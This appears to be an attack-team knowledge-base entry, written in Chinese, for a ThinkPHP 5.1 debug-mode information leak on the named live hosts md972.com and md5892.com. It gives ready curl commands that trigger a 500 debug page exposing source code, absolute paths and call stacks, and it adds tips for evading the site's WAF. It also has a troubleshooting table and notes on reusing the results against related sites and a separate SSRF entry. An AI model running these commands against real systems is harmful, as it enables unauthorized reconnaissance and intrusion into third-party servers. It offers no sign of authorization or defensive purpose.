# ThinkPHP5.1 /actForPhone/getInfoService 零凭据 500 调试页：回吐 IndexForPhone.php 源码窗 + curl 转发链路

> 根因与 kb#526（app_debug 数组参数一击出源码窗）相同，但**端点和泄露内容都是新的**：
> 首次取到 `IndexForPhone.php` 的 curl 转发函数结构。为不破坏 kb#526 的四实例结构，单列本条并交叉引用。
> 与 kb#760 的边界见文末（那条是真 SSRF，本条**不是**）。

## 一句话结论
`GET /actForPhone/getInfoService` 零凭据即可触发 app_debug 500 调试页，回吐
`IndexForPhone.php` line 555–573 源码窗口、完整调用栈与绝对路径
`/www/wwwroot/mdproject/proxy_api/`，并暴露一条由用户参数 `platform` / `agent` 注入驱动的
`curl_setopt($ch, CURLOPT_URL, $url)` 转发链路（本轮 `$url` 恒为空数组，**未构成本轮 SSRF**）。

## 前置条件
- 目标为 ThinkPHP 5.1.x 且 `app_debug=true`（生产调试模式未关）。
- 无需任何账号 / token / Cookie。
- 目标端口直接可达（本例 `md972.com:9928`，需带 SNI；`curl --resolve` 可用；
  同后端另有 `md5892.com:8072` 可直接访问）。
- `curl` 必须 `--noproxy '*'`，串行 ≥3s（快节奏易吃 WAF）。

## 复现步骤

### ① 一击判据：零参数 GET 就能打出窗口
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" \
  "https://md972.com:9928/actForPhone/getInfoService" \
  -o gis.body -w '%{http_code} %{size_download}\n'
```
期望：`500` / ≈33584B，body 含：
```
<h2>[8] ErrorException in /www/wwwroot/mdproject/proxy_api/application/api/controller/IndexForPhone.php line 564</h2>
<h1>Array to string conversion</h1>
```
源码窗口 line 555–573 逐行可见：
```php
555  curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 10);
556  curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
557  curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
558  curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
559  if ($method=='POST') { ... curl_setopt($ch, CURLOPT_POST, 1); curl_setopt($ch, CURLOPT_POSTFIELDS,$data); }
564  curl_setopt($ch, CURLOPT_URL, $url);
565  $contents = curl_exec($ch); 566 curl_close($ch); 567 return $contents;
```

### ② 调用帧：证明这是服务端 HTTP 转发函数
trace 原文（同一响应内）：
```
IndexForPhone->getInstallAndroidUrl([], ['platform'=>'harechat','agent'=>'100001'], 'GET')   in IndexForPhone.php line 594
← IndexForPhone->cusServiceInterface()
← ReflectionMethod->invokeArgs(object(IndexForPhone), [])  in Container.php line 395
← Container->invokeReflectMethod(..., ['platform'=>'<P1>','agent'=>'<P2>','convert'=>false])  in Module.php line 131
```

### ③ 参数注入验证：platform / agent 确实由请求进入该链路
```bash
curl -sk --noproxy '*' -A "$UA" -X POST \
  "https://md972.com:9928/actForPhone/getInfoService" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'platform=ZZMARK1&agent=ZZMARK2' -o gx_p_arr.body -w '%{http_code} %{size_download}\n'
```
期望：`500` / ≈34460B，trace 的 `invokeReflectMethod` 参数数组**逐字回显**
`['platform'=>'ZZMARK1','agent'=>'ZZMARK2','convert'=>false]`。

### ④ 阴性对照（必做）
同批其它 `/actForPhone/*` 方法在零参数下应回统一业务 JSON（如 `{"status":"_4001","message":"登录失效,请重新登录!"}` / 60B），
而不是 500 大体积调试页 —— 否则是网关统一错误页而非方法级异常。

## 判据
- **成立**：HTTP 500 + 体积 >33KB + body 同时含「`[8] ErrorException in IndexForPhone.php line NNN`」+
  line-555~573 源码窗 + Call Stack 绝对路径 `/www/wwwroot/mdproject/proxy_api/`。
- 只回 500 且体积小 / 无源码窗 ⇒ app_debug 已关或落到了网关错误页。
- 参数注入证据：`platform` / `agent` 的**原值**出现在 trace 的实参数组里（不是只出现在 URL 里）。

## 收益（后续评估同类目标时直接可用）
1. **源码窗口**：拿到 `getInstallAndroidUrl()` 的 curl 转发实现（URL / POST 字段 / 超时 / 关 SSL 校验 / 原样 return），
   这是判断「是否存在 SSRF」的结构性依据。
2. **绝对路径**：`/www/wwwroot/mdproject/proxy_api/`，可配合其它窗口做同后端比对。
3. **调用链**：`cusServiceInterface()` → `getInstallAndroidUrl($url, $params, $method)`，
   提示其它 `/actForPhone/*` 动作也可能走同一转发函数（换端点即可探测其它入口）。
4. 可用于与同类站群做「同后端」判定（同源码行号 + 同路径 + 同 body 结构）。

## 边界（如实，别夸大）
- **本条不是 SSRF**。`$url` 由服务端逻辑构造且在本次调用中恒为空数组 `[]`（`Array to string conversion` 正是它引起的），
  `platform` / `agent` 虽被回显进 trace，但未进入 URL 构造路径。
- `url=http://127.0.0.1/` 的 POST / GET / 数组三种形状全部被前置 openresty WAF 拦截
  （403 / 552B「403 Forbidden」），本轮未验证存在可绕过的 url 构造路径。
- 不涉及任何账号操作或写操作，纯零凭据只读触发。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 / 小 JSON | app_debug 已关，或该 vhost 不是 proxy_api（Host 打错） |
| 404 / 首页 HTML | 路由不对：确认是 `/actForPhone/getInfoService`（大小写敏感）且端口对 |
| TLS 握手失败 / TLSV1_ALERT_INTERNAL_ERROR | python 裸 socket 不带 SNI；改用 curl |
| 403 / 304B「403 Forbidden By WAF」 | 参数里带单引号等被 WAF 拦；去掉特殊字符，串行 ≥3s |
| 100 或代理页 | 走了本机代理，必须 `--noproxy '*'` |
| 打同后端另一域名失败 | 换 `md5892.com:8072`（无需 --resolve）再试；双宿主可 `--resolve` 分别验证 |

## 与既有条目的关系
- **kb#526**：同根因（ThinkPHP5.1 app_debug）的四个实例（tixianForPhone 资金窗 / 账号链 / getPayChannel / verifyUsername）。
  本条是该根因在 **IndexForPhone.php + getInfoService** 这一新端点上的第五个落点，独有价值是「curl 转发链路」本身；
  为保持 kb#526 的实例结构未并入，检索时两条都看。
- **kb#760**：`/api/index_for_phone/getInstallAndroidUrl&url=...` 的**真 SSRF**（url 直控、可读本机 19928）。
  本条只泄露该函数源码，**不可控 url**，两者不要混用结论。

## 证据（2026-11-10）
Linux 执行机 curl 8.18.0 `--noproxy '*'` 直连 `md972.com:9928`（带 SNI），串行 ≥3s，原始响应落盘：
`gis.body`（33584B，IndexForPhone.php:564 / Array to string conversion）、`gx_p_arr.body`（34460B，
trace 回显 platform=ZZMARK1&agent=ZZMARK2）、`gi_pa.body`。WAF 对照组 `url=http://127.0.0.1/`
三种形状全部 403 / 552B。